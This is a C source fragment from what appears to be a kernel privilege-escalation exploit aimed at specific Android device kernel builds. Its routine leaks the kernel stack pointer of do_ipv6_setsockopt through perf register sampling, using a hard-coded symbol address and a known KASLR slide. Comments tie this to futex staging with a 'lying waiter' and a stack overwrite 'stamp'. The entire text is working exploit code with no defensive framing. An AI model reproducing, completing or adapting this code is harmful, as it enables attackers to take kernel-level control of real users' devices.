#define REG_SP 31

/* do_ipv6_setsockopt in this build (kernel/vmlinux_y7s_A11.sym); the next
 * symbol is compat_ipv6_setsockopt, so the body spans 0x13F8 bytes. */
#define Y7S_DO_IPV6_SETSOCK_STATIC 0xffffff800906871cULL
#define Y7S_DO_IPV6_SETSOCK_SPAN   0x13F8ULL

/* ------------------------------------------------------------------ */
/* [2] WINDOW MEASUREMENT (replaces the X70 stack-base statistics)     */
/*                                                                     */
/* The stamp is the 264-byte copy do_ipv6_setsockopt() performs for    */
/* MCAST_JOIN_SOURCE_GROUP: it always lands at (SP of that frame)+0x30.*/
/* So instead of guessing the caller chain's depth from prologues (the */
/* bug that cost the first G3 run 0x40 of window), we sample OUR OWN    */
/* thread with perf SAMPLE_REGS_INTR while it hammers that exact call, */
/* and keep only samples whose IP lies inside do_ipv6_setsockopt.      */
/* Such a sample is by definition taken on this thread's kernel stack  */
/* inside that frame, and the frame's SP cannot change inside the body.*/
/*                                                                     */
/* SAFETY: this runs BEFORE the futex staging.  It writes 264 zero     */
/* bytes at W (and no other kernel state), then the staging places the */
/* lying waiter at E-0x1E0, and the single stamp overwrites the whole  */
/* window afterwards.  Nothing is consumed here.                       */
/* ------------------------------------------------------------------ */
static int setsp_probe(uint64_t *out_copy_sp)
{
    struct perf_event_attr a;
    size_t pgsz;
    void *ring;
    volatile struct perf_event_mmap_page *mp;
    unsigned char *base;
    uint64_t mask, tail = 0, t0;
    uint64_t lo, hi, sp_seen = 0;
    unsigned char buf[G3_W_SIZE];
    uint32_t self_tid = (uint32_t)syscall(SYS_gettid);
    uint32_t self_pid = (uint32_t)getpid();
    int fd = -1, sock = -1, agree = 0, alien = 0, foreign_ip = 0, bad_errno = 0;
    int i, j;
    int rc = -1;

    if (!g_slide) {
        lg("[setsp] no KASLR slide - refusing to sample\n");
        return -1;
    }
    lo = Y7S_DO_IPV6_SETSOCK_STATIC + g_slide;
    hi = lo + Y7S_DO_IPV6_SETSOCK_SPAN;

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 200;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << REG_SP) | (1ULL << 32 /*PC*/);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    for (i = 0; i < 3 && fd < 0; i++)
        fd = (int)perf_open_raw(&a, 0, -1, -1, 0);
    if (fd < 0) {
        lg("[setsp] perf open errno=%d\n", errno);
        return -1;
    }
    pgsz = (size_t)sysconf(_SC_PAGESIZE);
    ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) {
        lg("[setsp] mmap errno=%d\n", errno);
        close(fd);
        return -1;
    }
    mp = (volatile struct perf_event_mmap_page *)ring;
    base = (unsigned char *)ring + pgsz;
    mask = 2 * pgsz - 1;

    sock = socket(AF_INET6, SOCK_DGRAM, 0);
    if (sock < 0) {
        lg("[setsp] socket errno=%d\n", errno);
        goto out;
    }
    memset(buf, 0, sizeof(buf));    /* family 0 -> -EADDRNOTAVAIL, never a walk */

    t0 = mono_ms();
    for (i = 0; i < 6000 && agree < 64; i++) {
        uint64_t head;
        int eno;

        if (mono_ms() - t0 > KSP_WALL_MS) {
            lg("[setsp] wall-clock cap at iter=%d agree=%d\n", i, agree);
            break;
        }
        errno = 0;
        j = setsockopt(sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                       buf, (socklen_t)sizeof(buf));
        eno = errno;
        if (j != -1 || eno != EADDRNOTAVAIL) {
            bad_errno++;
            if (bad_errno <= 3)
                lg("[setsp] setsockopt rc=%d errno=%d (expected -1/%d)\n",
                   j, eno, EADDRNOTAVAIL);
        }

        __sync_synchronize();
        head = mp->data_head;
        __sync_synchronize();
        while (tail != head) {
            uint64_t off = tail & mask;
            unsigned char rec[64];
            size_t first = 2 * pgsz - (size_t)off;
            struct { uint32_t type; uint16_t misc; uint16_t size; } h;
            if (first > sizeof(rec)) first = sizeof(rec);
            memcpy(rec, base + off, first);
            if (first < sizeof(rec)) {
                size_t rest = sizeof(rec) - first;
                if (rest > 2 * pgsz) rest = 2 * pgsz;
                memcpy(rec + first, base, rest);
            }
            memcpy(&h, rec, sizeof(h));
            if (h.size < 8 || h.size > sizeof(rec)) break;
            if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
                uint64_t ip, tidw, abi, sp;
                memcpy(&ip, rec + 8, 8);
                memcpy(&tidw, rec + 16, 8);
                memcpy(&abi, rec + 24, 8);
                memcpy(&sp, rec + 32, 8);
                if ((uint32_t)(tidw & 0xFFFFFFFFu) != self_pid ||
                    (uint32_t)(tidw >> 32) != self_tid || abi != 2)
                    goto next_rec;
                if (ip < lo || ip >= hi) {
                    alien++;
                    goto next_rec;
                }
                if (sp < 0xFFFFFF8000000000ULL) {
                    foreign_ip++;
                    goto next_rec;
                }
                if (!agree)
                    sp_seen = sp;
                else if (sp != sp_seen) {
                    lg("[setsp] DISAGREE: two different SPs in one frame "
                       "(%#llx vs %#llx) -> geometry not deterministic\n",
                       (unsigned long long)sp_seen, (unsigned long long)sp);
                    goto out;
                }
                agree++;
            }
next_rec:
            tail += h.size;
        }
    }

    lg("[setsp] in-frame=%d other=%d foreign_sp=%d bad_errno=%d\n",
       agree, alien, foreign_ip, bad_errno);
    if (agree < KSP_NEED_AGREE) {
        lg("[setsp] only %d samples inside do_ipv6_setsockopt (< %d) -> STOP\n",
           agree, KSP_NEED_AGREE);
        goto out;
    }
    if (bad_errno) {
        lg("[setsp] the kernel did not answer -EADDRNOTAVAIL -> STOP\n");
        goto out;
    }
    {
        uint64_t expect = (uint64_t)G3_W_INPAGE - 0x30ULL;
        uint64_t e = (sp_seen & ~0x3FFFULL) + G3_E_INPAGE - G3_GREQS_DEPTH;

        lg("[setsp] copy_sp=%#llx in-page=%#llx (expect %#llx) -> W=%#llx E=%#llx\n",
           (unsigned long long)sp_seen, (unsigned long long)(sp_seen & 0x3FFFULL),
           (unsigned long long)expect,
           (unsigned long long)(sp_seen + 0x30ULL), (unsigned long long)e);
        if ((sp_seen & 0x3FFFULL) != expect) {
            lg("[setsp] in-page SP != %#llx -> the frame depth changed, STOP\n",
               (unsigned long long)expect);
            goto out;
        }
    }
    *out_copy_sp = sp_seen;
    rc = 0;
out:
    if (sock >= 0) close(sock);
    munmap(ring, 3 * pgsz);
    (void)ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    close(fd);
    return rc;
}
